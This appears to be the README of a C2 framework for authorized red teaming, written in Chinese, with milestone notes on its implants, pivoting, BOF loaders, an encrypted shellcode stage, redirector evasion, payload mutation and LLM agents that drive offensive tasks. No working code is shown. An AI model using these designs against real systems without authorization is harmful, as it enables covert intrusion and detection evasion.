# CyberStrike

CyberStrike 是 `Docs/` 中设计的下一代人机协同 C2 的实现工程。核心约束是
**AI 可拔插、零 AI 也能完整手工运行**：Teamserver、植入体、CLI/Web 构成可独立
工作的确定性子系统，AI 编排运行时、构建工厂、离线解析器都是可选的外部进程。

> 仅用于有明确授权的红队演练与渗透测试。设计依据见 `Docs/`，实施路线见
> `Docs/C2实现方案.md`。

## 当前状态

- **M0（完成）**：契约与工程骨架。
  - 五份 Protobuf 契约：上线协议、世界模型、任务/租约、能力契约、插件 ABI。
  - `buf lint`、Go + TypeScript 代码生成、初始 SQLite 迁移与幂等测试、CI。
  - `internal/wire` 确定性帧编解码与 golden/fuzz 测试。
  - 能力清单 JSON Schema、插件 ABI 说明、ADR 0001。
- **M1（完成）**：零 AI 人工闭环步行骨架。
  - Teamserver：单写协程 SQLite、Outbox 分发器 + 事件总线、内存只读图投影；
    世界模型 v1（Host/Endpoint/Session/Identity + CONTROLS/EXPOSES）；
    任务状态机 v1（幂等键、租约初版、最小 RoE 范围检查、Blob 卸载）；
    HTTP/1.1 + `Noise_IK` 网关（每植入体密钥、显式 nonce 重放窗口）。
  - `c2ctl`：login、listener、implant enroll、sessions、run、task、
    capabilities、events、trace、artifact。
  - Workhorse Linux 植入体：`whoami` / `hostname` / `ps` / `ls` / `cat`，
    原生系统调用、结构化 Protobuf 回执、ExecutedTaskRing 雏形。
  - `tests/e2e` 真实拉起三个二进制验证上线、任务、Trace、事件与杀进程重启恢复。
- **M2（完成；原生 Stage-0 为实验原型，边界见下）**：
  - L3 Pivot 多路复用 + `c2ctl socks` 本地 SOCKS5（gRPC Tunnel → PIVOT 帧 →
    植入体原生 connect），支持半关闭与有界队列，活跃代理时轮询升档到 50ms。
  - `c2ctl build`：单次载荷密钥、Kill-Date、`-ldflags` 内嵌配置编译 Workhorse，
    并登记 payload 血缘；`payloads` 查看。
  - `linux.upload` / `linux.rm`、footprint 台账、`cleanup plan/run` 自动核销；
    `implant revoke` 吊销密钥并立即丢弃现存 transport；`sessions close`。
  - `c2ctl download` / `c2ctl upload`：按 64KiB 分片、`.part` + 状态文件断点续传、
    可选速率限制；下载大分片经 Blob 卸载后用 `artifact get` 取回。续传状态记录
    位图 SACK（`BlobAck.sack_bitmap`/`chunk_size`/`total_chunks`），重传只补
    缺失分片，同时兼容旧 `offset` 状态文件。
  - 分片上传：`linux.upload_chunk`（按 offset 写、truncate、AT_LEAST_ONCE 可重试）
    与 footprint 去重，一个目标路径只产生一条待清理足迹。
  - OOB 旁路（`internal/oob`、`c2ctl oob serve/offer/put/get`）：分片在客户端以
    XChaCha20-Poly1305 加密，AAD 绑定 `transferID|chunkIndex`；token 受限的
    OOB Hub 只接触密文，支持 TTL 过期与远端 burn；出站被阻断时返回已上传块
    位图，供 SACK 回退。
  - P2P 中继：`linux.p2p_listen` 支持三种传输——`transport=tcp`（原样 TCP
    转发到 `target`）、`transport=relay`（L3 隔离中继：父节点在本地接收子
    节点的 HTTP 载体请求，封装为 `FRAME_TYPE_RELAY` 经已认证轮询通道交给
    Teamserver 处理）和 `transport=smb`（Windows SMB Named Pipe，
    `\\.\pipe\<name>`）。子载荷用 `c2ctl build --server-url http://<parent>`
    或 Windows 下 `--server-url pipe://<name>` 指向父节点，经父节点完成
    Noise_IK 上线、轮询与任务执行。
  - L3 信用窗口流控：`PivotCredit` 帧管理每流信用，初始窗口 64 KiB、
    16 KiB 分片；父节点写端或 Teamserver 消费端归还 credit，额度不足时阻塞，
    并保留全局出站上限。
  - `linux.bof`：x86-64 COFF 解析、节加载、重定位、可执行内存与 MS x64 ABI
    调用（linux/amd64）。
  - Windows 平台与 Ghost 档：Windows 主机信息、`whoami`/`ls`/`ps`/`cat`/
    upload/rm；`c2ctl build --goos windows --goarch amd64 --ghost` 构建
    `-tags ghost` 的裁剪档，不编译 Pivot/P2P 引擎。Go Ghost 档启动前做调试器
    预检（`IsDebuggerPresent` / `CheckRemoteDebuggerPresent`），休眠切分为
    小片并清理临时缓冲。另有原生 C Stage-0 实验原型
    `implant/ghost/stage0/stage0.c`（环境门控、BCrypt AES-256-GCM 解密、
    RW→RX W^X 调用与擦除），由 `scripts/build-ghost-stage0.sh` 用 mingw-w64
    构建，`TestM2GhostStage0NativeLoader` 在 Wine 下用 x64 汇编 Stage-1 存根
    验证解密执行与篡改拒绝。该原型以“密封 PIC blob + 密钥十六进制参数”运行，
    尚未接入 `c2ctl build` 流水线，也未实现完整 Ekko/Foliage 定时器睡眠加密。
  - Windows COFF/BOF：VirtualAlloc 分节加载、重定位、`__imp_` 导入槽与
    `DLL$Func` 动态解析（`KERNEL32$...` 等）；Beacon API 兼容子集
    （DataParse/DataInt/DataShort/DataLength/DataExtract/DataPtr、
    FormatAlloc/Reset/Free/Append/Printf/ToString/Int、BeaconPrintf/
    BeaconOutput/BeaconIsAdmin、BeaconAddValue/GetValue/RemoveValue、
    BeaconGetSpawnTo/GetCustomUserData、token 与 spawn/inject 桩、
    toWideChar）；`BofResult` 回传输出；`c2ctl bof` 支持
    `--arg s:/z:/b:/i:/S:` 参数打包。
  - e2e 覆盖以上全流程（含 M2 剩余项：`TestM2CreditFlowAndL3Relay`、
    `TestM2WindowsNamedPipeP2P`、`TestM2OOBCLIEncryptedRoundTrip`、
    `TestM2GhostStage0NativeLoader`），不启动 `agentd`、不配置 LLM；Windows
    分支在本地 rootless Wine 下验证（无 Wine 时自动跳过）。
  - M2 边界：BOF/Beacon API 是兼容子集而非 Cobalt Strike 全集；Go Ghost 档未做
    全代码段睡眠加密；原生 Stage-0 仍为实验原型；OOB 为独立 Hub/CLI 数据面，
    尚未与任务引擎自动切换。
- **M3（核心边缘前置闭环完成；管理面 mTLS 强制与部分基建编排待补）**：
  - 边缘网关 `edge/gateway`（无状态、仅 stderr 日志、内存中保存 Profile 与
    短期缓存）：TLS 上终结 HTTP/1.1、HTTP/2 与 WebSocket；L1 准入含 Host 精确
    绑定、Method/Path 路由、JA3 允许/拒绝列表、静态 ASN/CIDR 围栏、按请求
    nonce 的时间窗 HMAC 边缘令牌、旋转布隆过滤器防重放。
  - 统一失败预言机：任何准入/解码/回源失败都走同一诱饵路径（可配置
    `--decoy-url` 反代，否则内置高仿真业务页），不返回差异化错误。
  - 回源隧道：边缘主动发起 `EdgeBackhaulService.Connect` 双向 mTLS 流；服务端
    证书由控制面 CA 签发，边缘客户端证书由独立边缘 CA 签发；服务端校验
    role=edge、serial 与节点 ACTIVE 状态，只接受 `/v1/handshake`、`/v1/poll`
    原始 L2 密文转发与遥测，不接受任何控制面管理 RPC。撤销边缘节点会即时
    下发 `EdgeRevoked` 并断开回源流。
  - 结构化 L1 塑形：JSON Profile 描述字段位置（payload/timestamp/chaff）、
    `base64url_nopad` 编解码、Header/Query 令牌位置与 chaff 长度/字母表；
    多版本同路径共存、Profile 发布后经回源流热推送，无需重启边缘或控制面；
    `profiles/example-saas-telemetry.json` 为示例。
  - 边缘生命周期与迁移：`c2ctl edge create/list/revoke`、`profile publish/list`、
    `listener endpoints`（`UpdateEndpoints` 控制帧推送给存量会话）；
    植入体支持按优先级排序的主/备端点自动切换，并在 `UpdateEndpoints` 后
    计划迁移；保持同一 Noise_IK transport 与 session ID。
  - 静态信封加密：`--passphrase-file` 触发 Argon2id 派生 KEK（`mlock` +
    `MADV_DONTDUMP`），解密 `key_envelope.sealed` 中的 db/blob/vault 三个 32
    字节 DEK；数据库通过 `modernc.org/sqlite/vfs/xts` 使用 AES-256-XTS 页级
    加密（rollback journal + `synchronous=FULL`，加密模式不支持 WAL），Blob
    使用 HKDF-SHA256 派生的逐文件密钥 + XChaCha20-Poly1305，服务端 Noise 静
    态密钥与 CA 私钥用 vault DEK 密封。`c2ctl key shred`（M7 起需 `--confirm` +
    `--confirm-phrase SHRED-ENVELOPE` + 离线 Ed25519 `--hardware-key` 断言）覆写并删除
    密钥头后 DB/Blob 不可解密；`--deadman-timeout` 默认执行可逆冷锁（关闭服务、
    驱逐内存密钥、保留密钥头，重启输入口令即可恢复），不自动焚毁。
  - 分域 PKI：控制面 CA 与边缘 CA 物理隔离；`c2ctl pki issue-role` 签发
    operator/ai/builder/analyzer 短效证书，`pki revoke/list` 维护吊销台账；
    离线 Ed25519 冷端签名密钥由 `c2ctl pki cold-root` 本地生成、不上传服务端。
  - 控制面 mTLS：独立 `--admin-mtls-addr`（默认 `127.0.0.1:7445`）终结
    `ControlService`；服务端证书由控制面 CA 签发，客户端必须持已登记、
    未吊销的短效角色证书。每 RPC 复核证书角色/序列号/过期与吊销状态，
    按最小权限矩阵授权（operator 全量；ai 只读+任务编排，禁止管理与 Tunnel；
    builder 允许 `GetServerInfo/ListListeners/EnrollImplant/GetEdgeBundle/
    RecordPayload/ListPayloads/Keepalive`；analyzer 允许
    `GetServerInfo/GetArtifact/ListEvents/WatchEvents/ApplyGraphDiff/Keepalive`，
    M5 按构建与离线解析需要扩展）。吊销后下一次 RPC 立即
    `PermissionDenied`，活动 `WatchEvents` 等服务端流被同步取消。
    `c2ctl login --cert/--key/--ca` 支持证书登录，旧 token 管理端口保留作
    首次签发角色证书的 bootstrap 通道。
  - 验证：`internal/edge` 单测覆盖 HTTP/1.1、HTTP/2、WebSocket、诱饵、重放、
    JA3/CIDR 拦截；`tests/e2e` 的 `TestM3EdgeEnvelopeLifecycle` 覆盖真实二进制
    的加密启动、多层边缘、v1/v2 热更新、主边缘失联切换、UpdateEndpoints 迁移、
    边缘吊销与恢复、DB/Blob 密文检查与密钥头焚毁；`TestM3DeadManFreezeAndUnlock`
    覆盖死手开关冷锁与口令恢复；`TestM3ControlMTLS` 覆盖证书登录、角色权限
    拒绝、builder/analyzer 受限 RPC、既有连接吊销与活动流取消。
- **M3 后续项**：`--admin-addr -` 已支持关闭 legacy token 管理端口并全局
  禁用 token 登录/鉴权（含 Web Login），仅保留角色证书 mTLS（仍须保留至少
  一个控制面监听）；仍待按具体 Agent 细分角色证书并与 MCP 衔接；真实
  GeoIP/ASN 情报源；ACME 证书与云 API IaC 编排/域名资产池；塑形低频词典
  编码与金丝雀字节码；DoH/Dead-Drop 备用载体；进程内无重启解锁（当前冷锁后
  需重启进程并重新输入口令）；一次性载荷托管。
- **M4（治理闭环核心完成；完整 React/Connect 二进制与跨跳拓扑联动待补）**：
  - 能力注册中心：内置能力带完整契约字段；支持 YAML manifest 解析与三条硬
    Linter 门禁（有状态必有 cleanup_recipe_id 与 cleanup_param_map；有状态或
    noise_tier ≥ 3 必须 AT_MOST_ONCE；必须有 output_normalizer 或 blob_route）；
    `--capability-dir` 启动加载、`c2ctl capability lint/publish`、DB 持久化与
    `ListCapabilities.manifest_json`。清理足迹由 manifest 的 footprint 合约
    驱动，`cleanup run` 使用足迹保存的 cleanup_params_json。
  - CEL 策略引擎（`cel.dev/cel-go`）：五阶段确定性裁决管线；代码级 RoE 硬
    围栏（CIDR 越界、OUT_OF_SCOPE/DO_NOT_TOUCH、无 disruptive 许可的 L4）永远
    HARD_DENY，AI 与人类 `--force` 均不可越过；`--force` 只把 OPSEC 裁决降级
    为 ALLOW_WITH_WARNING 并将目标标记 StateDirty。结构化 `PolicyVerdict` 含
    命中规则、track、policy/roe 版本、evidence JSON 与同意图低噪替代能力。
    `c2ctl policy simulate/list/apply`；热重载前强制跑回归用例（弱策略包被
    拒绝），新策略包持久化到 `policy_bundles` 并在重启后保持活动。
  - HITL 与战术包络：`envelopes` 支持 VRF/目标实体/CIDR/能力/意图标签/最大
    噪级/风险预算/过期时间/策略版本绑定；风险预算原子扣减，耗尽/过期/撤销
    即失效。L3/L4 无有效包络进入 `PENDING_APPROVAL` 与审批队列；
    `c2ctl approvals list/approve/reject`。审批时校验实体 epoch、policy/roe
    版本与 world version（审批期间图谱或策略变化 -> `INVALIDATED_STALE`），
    派发前再次校验实体 epoch 与策略版本。
  - 租约与栅栏令牌：`AcquireLease/RenewLease/ReleaseLease/ListLeases` 与
    `c2ctl lease acquire/renew/release/list`。`SHARED_READ` 支持多个并发持有者
    （`session_lease_holders`，每个持有者独立单调 fencing token），持有者以
    自己的 token 提交只读任务并独立续约/释放；仍有共享读者时独占写请求返回
    冲突，仅更高优先级（数值更小，如人类 1 抢占 AI 3）可抢占并递增会话栅栏、
    取消被抢占者未派发任务为 `CANCELLED_PREEMPTED`。`EXCLUSIVE_MUTATE`
    校验独占持有者与 token，旧令牌返回 `Aborted: stale fencing token`；
    `c2ctl lease list` 输出全部 HOLDERS，租约事件写入 outbox/audit。
  - 任务状态机补全：`PENDING_APPROVAL -> QUEUED/REJECTED_HUMAN/INVALIDATED_STALE`；
    `CancelTask` 对未派发任务本地取消、对已派发任务发送 P0 `CancelTask` 控制帧，
    目标确认 `CANCELLED_ON_TARGET`，竞态回执收敛为 `COMPLETED_AFTER_CANCEL`
    且照常清洗/登记足迹；超时任务转 `PROBING_TARGET` 并发送 P0
    `ProbeTaskState`（缓存回执可找回；AT_MOST_ONCE 未收到/已逐出进入
    `UNCERTAIN_MANUAL_CHECK`，绝不盲目重发）。
  - 时间驱动生命周期收敛：Teamserver 后台按 `--reconcile-interval` 扫描（默认
    15s），按会话 `sleep_sec`/`jitter_pct` 加 `--session-offline-grace`（默认
    30s）和 `--session-lost-grace`（默认 30m）识别 `SUSPENDED_OFFLINE` 与失联，
    离线父会话会把未再联系的 P2P 后代一并挂起；失联后未派发任务转
    `CANCELLED_LOCAL`、在途任务转 `UNCERTAIN_SESSION_LOST`、待审批单取消，
    并强制释放租约且递增 fencing，写 `session.offline`/`session.lost`、
    `lease.expired`/`lease.reclaimed`。恢复轮询先重发 P0 探测/取消对账，
    不重放 `AT_MOST_ONCE` 原任务；独占与共享租约过期由统一逻辑同步或后台释放。
    新建任务期限取 `max(2m, 2×最坏轮询窗口)`，避免长睡眠队列在下一次轮询前被 TTL 清理。
  - Web 操作工作台（V1，按 `Docs/33-前端布局全面分析.md` 落地）：Teamserver
    `--web-addr`（默认 `127.0.0.1:7446`）提供 `/ui/` 零构建单二进制内嵌工作台
    与 Connect 兼容一元 JSON 入口 `/cyberstrike.v1.ControlService/<Method>`。
    界面全中文（`zh-CN`），采用顶栏 + 左侧导航轨 + 会话树/P2P 树 + 中央资产矩阵
    与世界模型简图 + 右侧实体检视/治理摘要 + 底部 C2 控制台/任务/事件 Dock；
    支持 `Ctrl+K` 命令面板、`Ctrl+B` 侧栏、`Ctrl+反引号` Dock、VRF 过滤、
    明亮/黑暗主题切换与 `cs_theme` 本地持久化。
    “载荷锻造工厂”可在浏览器内创建监听器（RoE CIDR）、选择 Windows/Linux 与
    Ghost 档、配置休眠/抖动/失效时间、生成并下载 Workhorse 载荷，自动登记植入体
    与载荷血缘。创建 HTTP 监听器时 Teamserver 会立即在本机绑定 URL 对应的
    `host:port`（`--implant-addr` 已覆盖则复用该端口，否则启动新的 HTTP 入口）；
    绑定失败会回滚监听器创建，Teamserver 重启会自动恢复已有 ACTIVE 监听器端口。
    构建接口由 `--web-build-source`（默认 `.`，需源码与 Go 工具链，
    目录无效时禁用并提示）、`--web-build-go`、`--web-build-timeout` 控制。
    C2 控制台支持 `whoami/hostname/ps/ls/cat/stat/rm/bof`、`run [--force] <能力>
    [JSON]`、`use/task/tasks/cancel/claim/release/events/help`，会在所选会话上创建
    任务、轮询状态并展示结果。任务结果经 `/api/web/tasks/<id>/result` 解码为
    结构化 JSON（大结果从 Blob 回读），控制台不再显示原始 Protobuf 字节。
    右侧“文件”抽屉支持按会话浏览目录、分块下载、上传与删除（Web 单文件上限：
    下载 64MiB / 上传 32MiB；上传与删除经人工确认后使用 `--force` 并登记足迹）。
    右侧检视还支持独占接管、释放租约、活动/级联取消、关闭会话与吊销植入体；
    HITL 审批、战术包络、租约、策略规则/模拟、产物检查、载荷血缘、能力契约、
    事件时间线与清理台账均保留在新工作台对应视图中。
  - 测试：`internal/policy`、`internal/capability`、`internal/task` 补齐单测；
    `tests/e2e` 新增 `TestM4GovernanceLifecycle`（linter、策略模拟/热重载回归/
    弱策略拒绝、HITL 审批与失效、包络预算、取消、AI 租约被人类抢占与旧令牌
    拒绝、RoE --force 硬拒、世界图）与 `TestM4WebGovernanceConsole`（静态 UI、
    Connect-JSON 登录/监听器创建/策略/世界图/包络/审批/错误码，以及真实 Web
    载荷构建与下载）；生命周期单测覆盖假时钟
    级联/恢复/失联/TTL/租约过期，e2e 新增
    `TestM4LifecycleReconcileOfflineRecoveryAndLostConvergence`。
- **M4 后续项**：P2P 子会话经 L3 RELAY 上线时自动登记
  `parent_session_id` 与 `P2P_CHILD_OF` 边；`CancelSessionTasks` /
  `c2ctl sessions cancel-tasks --cascade` 可跨跳取消父子会话树中的活跃任务
  （`QUEUED` 本地取消，已派发任务下发 P0 `CANCEL_TASK` 并进入
  `CANCEL_REQUESTED`）；能力清单已接入离线 Ed25519 冷端公钥强验签
  （`--capability-pubkey`、`c2ctl capability sign`、publish
  `--key/--signature-file`，启动时校验持久化清单与 `--capability-dir` 的
  `.sig`）；共享读租约已实现多持有者、独立 fencing token、竞争与高优先级
  抢占；后台生命周期收敛已补齐会话离线/级联、失联任务终态与租约过期/回收。
  Web V1 已可完成无 CLI 的监听器创建、载荷生成下载、会话控制与常用任务；
  仍待 Docs/33 的 V2/V3 能力（WebGL 拓扑、透明代理流控表、凭据金库、AI 脱敏
  抽屉、载荷计分卡/YARA/KVM 回归、流量 DSL 工坊、PTY 等）以及 React/Connect
  二进制流实时推送、CEL 强类型 Protobuf 变量声明。

- **M5（构建验证工厂与离线解析闭环完成；更多语言/解析器与行为靶机待补）**：
  - 构建工厂 `internal/buildfactory`：声明式 `BuildSpec`（目标 OS/架构/Ghost/
    特性、监听器/边缘 URL、变异档位 0–3 + seed、验证超时与最大重试、卫生
    规则、sleep/jitter/kill-date）；`go build -trimpath -buildvcs=false -s -w
    -buildid=` 且 `GOPROXY=off/GOTOOLCHAIN=local/CGO_ENABLED=0`；L1 链接期盐、
    L2/L3 确定性变异表经 `-overlay` 替换 `mutation_generated.go`，同种子可复现、
    不同种子产物字节与变异指纹不同。Workhorse `--self-test` 无网校验内嵌
    配置/密钥并运行本地能力，心跳与自检携带变异指纹；新增只读 `linux.stat`。
  - 静态预检与诊断：源码绝对路径泄露、禁用字符串、明文域名（大小写不敏感）、
    私有正则规则（fail/warn）、ELF/PE RWX 节、可疑节名与节区熵告警；产出结构化
    `Scorecard`；失败不签发输出、不登记血缘，成功记录 payload lineage
    （BuildSpec 快照 + Scorecard + kill-date + sha256）。
  - 执行沙箱 `internal/sandbox`：`unshare -Urn` 用户+网络命名空间、`prlimit`
    CPU/文件大小/句柄/core=0、超时与进程组强杀、输出截断、结构化诊断；请求的
    `unshare`/`prlimit` 缺失时 fail-closed 拒绝执行；`cmd/builder` 仅用 builder
    角色最小权限（token 或 mTLS 证书）调用构建 RPC。
  - 离线解析：`analyzer.proto` 定义 `OfflineFact/OfflineEdge/GraphDiff`；
    `ApplyGraphDiff` 校验 artifact sha256、归属 VRF 后在同一事务原子写入
    observation/锚点/规范节点/边/outbox，按 `(artifact_id, parser_version)` 幂等
    （重复返回 `duplicate=true`）。`internal/analyzer` 做内容路由：JSON/配置、
    文本密钥扫描、ZIP（防路径穿越/符号链接/加密/条目数/大小/压缩比/嵌套深度）
    与 Minidump（头部/流表边界/有界字符串提取），并解包 `FileContentResult`
    任务产物；事实仅含指纹与脱敏字段，不落明文 secret。
  - `cmd/analyzer-worker` 只读单个 blob、严格 protojson 输出；`cmd/analyzer`
    轮询 `artifact.created`、在 `internal/sandbox` 中运行 worker、严格校验
    Graph Diff 后回写，状态持久化保存 `(artifact_id, parser_version)` 结果，
    崩溃或恶意输入只记录失败诊断，不退出流水线。
  - 清理与报告：`ListFootprints` 按会话创建时间倒序 + 足迹 LIFO（启发式拓扑
    倒序）；`c2ctl cleanup run` 在 `linux.rm` 提交后追加 `linux.stat` 只读二次
    核销并校验 `exists=false`。`c2ctl report [--format md|json]` 导出确定性
    报告（会话、世界图 Label/节点/边、任务、清理台账、载荷血缘、Outbox 时间线）。
    `buildspecs/example-build.yaml` 为示例配方。
  - 测试：`internal/sandbox`、`internal/analyzer`、`internal/buildfactory`、
    `internal/report` 单测与 `TestM5BuildFactoryAnalyzerAndCleanup` e2e 覆盖
    两种子差异/自检、过度变异崩溃诊断、预检拦截明文泄漏、builder/analyzer
    mTLS 最小权限、ArtifactCreated→解析→GraphDiff 闭环、重复解析幂等、恶意
    ZIP/Minidump 拒绝、倒序清理+二次核销与报告导出。
- **M5 后续项**：更多语言/工具链（C/ASM、Rust、Zig）与真实 LLVM Pass 变异、
    QEMU/KVM 行为回归与 Mock Listener；AD/云 IAM 图谱与带权攻击路径、源码/
    配置深度审计；能力清单冷端签名强验签、武器库/Playbook/0-day 指纹联动；
    HTML/PDF 报告与 ATT&CK 映射。

- **M6（AI 编排运行时与原生 MCP 适配器完成；外部模型质量与更复杂 Playbook 编排待演进）**：
  - `internal/redact` 双向可逆语义脱敏：`SEMANTIC_BALANCED`（角色词缀保真 +
    单调编号）、`PARANOID_BLIND`（纯编号）、`STRICT_LOCAL`（强制本地模型路由）；
    `SREF_NNN`/`SESS_NNN` 句柄化，Tier 1 凭据永不以明文进入上下文；IPv4 按 /24
    子网归属映射到 `198.18.0.0/15` 且保留主机位，`/24` 及以上 CIDR 可映射；
    项目级映射表单调追加并原子持久化（0600，仅本地）。入站 `RestoreJSON` 走
    JSON AST + Schema 校验，任何不在映射表中的合成词元（如 `H_FAKE_999`、
    `SREF_888`、未知 `198.18.x.x`）返回 `E_UNMAPPED_REDACTION_TOKEN` 并整包
    回滚；免费文本 `ProjectText` 对已知真实值做最长优先替换。
  - 污点隔离：`board` 将世界模型投影为确定性子图（实体/边按固定字节序排序，
    静态/准静态前缀稳定），目标侧自由文本（Banner、OS build、进程路径、
    Artifact 摘要等）与可信结构化字段物理拆分；每次请求生成新的 64 位随机
    边界并转义恶意闭合标记；`TaintFence` 包裹不可信数据块。
  - 原生 MCP 服务 `internal/mcp`：JSON-RPC 2.0 over stdio 与 HTTP/SSE
    （POST `/mcp` 与批量请求，GET SSE 服务端通知）；`initialize` / `ping` /
    `tools/list`（按角色过滤、固定字典序、动态由 `ai_allowed` 能力契约派生）/
    `tools/call` / `resources/list` / `resources/templates/list` /
    `resources/read`（`world://vrf/<vrf>/graph`、`world://graph`、
    `world://vrf/<vrf>/roe`、`cyberstrike://capabilities`、`artifact://<sha>`）/
    `resources/subscribe` / `resources/unsubscribe`。工具集按角色裁剪：
    recon 仅低噪只读能力；planner 零执行；executor 可提交 AI 允许能力与租约/
    取消；evasion 只读+载荷血缘；offline_analyst 只读。绝不暴露 revoke/shred/
    issue/publish/decide_approval 等管理接口，`force` 参数被硬拒绝。
  - 异步票据：能力工具只提交任务并立即返回强类型 `TaskTicket`（ticket_id、
    status、session_ref、fencing_token、timing、governance、approval_card_id、
    matched_rule、suggested_alternatives、runtime_directive），不等待目标回执；
    `wait_for_events` 在事件/回执到达时返回紧凑摘要，未终结任务不阻塞 LLM；
    `task_ticket_status`、`get_artifact_summary`（不返回原始字节）、
    `query_world_graph`、`query_attack_paths`（确定性 OPSEC 加权最短路）、
    `query_unexplored_frontier`、`acquire/renew/release_session_lease`、
    `cancel_task`、`list_payloads`。服务端事件流映射为 `notifications/
    task_settled`、`approval_decided`、`lease_preempted`、`entity_split` 与
    `notifications/resources/updated`；新增 `approval.decided` outbox 事件。
  - AI 编排运行时 `internal/ai` + `cmd/agentd`：五类隔离角色（recon/planner/
    executor/evasion/offline_analyst）；agentd 必须持 `role=ai` 的短效 mTLS
    证书；能力执行只经 `mcp.Server` 工具层（`RoleCaller`），不直接调用
    `CreateTask`。确定性三段式上下文构建（静态指令+工具 Schema → 目标/约束 →
    动态投影/草稿），工具与 JSON 字段固定排序；本地意图编译器在调用前做
    Schema/禁用词/`force` 预检（失败不污染 Teamserver 账本）；PENDING_APPROVAL
    自动生成结构化 `ApprovalCard`（关联清理配方、证据、策略规则）；策略拒绝
    建议替代能力、人类驳回理由、EDR 拦截与租约抢占转为持久约束注入下一轮。
    检查点原子持久化（可跨重启恢复 PARKED 状态）、轨迹账本 JSONL 记录模型
    决策/票据/唤醒/审批卡/策略/Token/费用；`wait_for_events` 停车期间零模型
    调用；步数/Token/费用/连续无进展与重复结果循环检测触发自动挂起
    （`budget.steps_exhausted`、`no_progress.loop_detected` 等）。
  - 分层模型路由：fast/deep/local 三档 + 按角色默认路由、同 Agent 粘滞亲和、
    RPM 滑动窗口、错误自动降级备用端点；本地隐私锁定（`offline_analyst` 与
    `STRICT_LOCAL` 永不选中云端端点）；OpenAI 兼容 `/chat/completions`
    客户端（支持 tool_calls、usage 与费用核算）；`models/example-models.yaml`。
  - 测试：`internal/redact`、`internal/board`、`internal/mcp`、`internal/ai`
    单测覆盖映射/幻觉词元/注入边界、角色过滤、票据恢复、Resources、异步等待、
    SSE/HTTP、通知、检查点重启、预算/循环熔断、模型路由/故障转移/本地锁定；
    `TestM6MCPAndAgentRuntime` e2e 覆盖真实 mTLS AI 证书、MCP stdio 全链路、
    等待沉睡 2 秒 Beacon 的异步票据与事件唤醒、高噪能力 HITL 审批与驳回、
    RoE 硬拒、合成词元拒绝、stdio 服务端通知、agentd 对接模拟 LLM 的完整
    编排闭环、AI 归属任务与步数预算自动挂起。
- **M6 后续项**：更多模型供应商原生协议与 TPM 限流；持久化多 Agent 并发调度
  与 Playbook DAG 执行器；基于世界模型快照的离线回放评测界面；更细粒度
  置信度与语义脱敏（如自适应 Tier 4 文档分类）；MCP Streamable HTTP 会话
  头/断线续传与标准客户端兼容矩阵。

- **M7（硬化与实战前验收完成；长期外场情报与真实硬件 FIDO2 集成可继续演进）**：
  - 单张诊断视图：ControlService 新增 `GetDiagnostics`（operator 专用，AI 角色
    明确拒绝）与 `c2ctl diagnose --trace/--task/--session [--format md|json]`；
    聚合 sessions、tasks/transitions、leases、footprints、outbox events 与
    audit_ledger，按 control/transport/session、governance.hitl、governance.lease、
    governance.policy、implant.poll_window、implant.ack_loss、task.manual_check、
    analyzer.offline_parse、cleanup.footprints 等层输出结构化 findings 与
    `probable_layer`，可定位“卡在审批、租约、策略、传输/种植体、解析还是清理”。
  - 失陷处置 Runbook：`internal/runbook` 固化 Docs/31 五级场景（implant/edge/
    ai/operator/teamserver）；`c2ctl incident list/show/run` 可执行 L1–L4 吊销、
    任务取消失效、AI 租约人类抢占与 fencing 递增、包络冻结；L5 默认
    `--mode freeze` 调用可逆 `FreezeServer`（写审计、驱逐内存密钥并退出，保留
    `key_envelope.sealed`，重启输入口令可恢复）；仅 `--mode shred` 才不可逆。
  - 不可逆动作强化：`ShredEnvelope` 服务端强制 `confirm=true`、
    `confirmation_phrase=SHRED-ENVELOPE` 与 Ed25519 硬件密钥断言（Teamserver
    `--shred-pubkey` 固定离线公钥），验签通过后先写 `key.shred` 审计再覆写删除
    密钥头；`c2ctl pki cold-root --pub-out` 导出 PKIX 公钥；`c2ctl key shred`
    缺少任一确认都在本地与服务端双侧拒绝。
  - 进程/内存与供应链硬化：Teamserver/agentd/builder/analyzer/worker 启动时
    设置 `RLIMIT_CORE=0`（`internal/harden`，Linux），配合既有 mlock/MADV_DONTDUMP；
    `scripts/supply-chain-check.sh` 校验 `deps.lock`（go.mod/go.sum SHA-256）、
    `go mod verify`、无 `replace/exclude`、沙箱零外网接口与 fail-closed 测试、
    信封/memlock/预检回归；`deps.lock` 固化依赖清单哈希。
  - 混沌与压力验证：`internal/store/stress_test.go` 16×25 并发事务压测
    outbox+audit 并 `PRAGMA integrity_check`；`internal/sandbox` 验证隔离网络
    命名空间仅有 `lo` 无外部接口；`TestM7HardeningDiagnosticsChaosAndRunbooks`
    e2e 覆盖诊断 Markdown/JSON、HITL probable layer、8 路并发任务、暂停植入体
    后创建排队任务并硬杀/重启 Teamserver 恢复提交、五级 Runbook 列表、
    AI 证书吊销+租约抢占+任务 `CANCELLED_PREEMPTED`、可逆冷锁后口令恢复会话。
  - 交付文档：`Docs/M7失陷处置Runbook.md`、`Docs/M7授权项目启用检查单.md`。
- **M7 后续项**：FIDO2/WebAuthn 硬件令牌原生断言（当前为等价离线 Ed25519
  PEM 断言接口）；长周期多日无人值守 soak 与真实公网边缘混沌；全量内存
  forensic 自检；诊断视图进一步接入 Web 图形化时间线。

## 目录

```
proto/cyberstrike/v1/   五份契约与共享消息
gen/go/                 生成的 Go 代码
schema/                 capability manifest JSON Schema
internal/store/         嵌入式 SQLite 迁移、单写协程、Outbox、审计
internal/wire/          L3 帧确定性编解码与校验
internal/worldmodel/    世界模型 v1：观测、归并、规范节点/边、图投影
internal/task/          任务状态机 v1、派发、结果归一化、footprint 生命周期
internal/gateway/       植入体 HTTP/Noise_IK 网关
internal/pivot/         服务端 L3 Pivot/SOCKS/RELAY 流管理、信用窗口流控
internal/oob/           OOB 加密分片数据面（XChaCha20-Poly1305、Hub/客户端）
internal/transfer/      分片 SACK 位图、缺失范围与编码
internal/coffload/      x86-64 COFF 加载器与 MS x64 ABI 调用（Linux/Windows）
internal/beacon/        Windows Beacon API 兼容子集（BOF 回调）
internal/envelope/      Argon2id 密钥信封、DEK 管理与数据密封
internal/memlock/       mlock 锁页内存（KEK/DEK，免 GC/免 swap/core）
internal/pki/           控制面/边缘分域 CA、角色证书、冷端 Ed25519 签名
internal/shaping/       结构化 L1 流量 Profile、时间窗 HMAC 令牌与编解码
internal/edge/          边缘准入、JA3、防重放、诱饵、回源流与 WebSocket
internal/policy/        CEL 五阶段策略引擎、默认规则包、回归与替代推荐
internal/server/        Teamserver 启动、gRPC 控制面、鉴权与令牌
internal/noisechan/     Noise_IK 配置与显式 nonce 封装
internal/blob/          内容寻址 Blob 存储
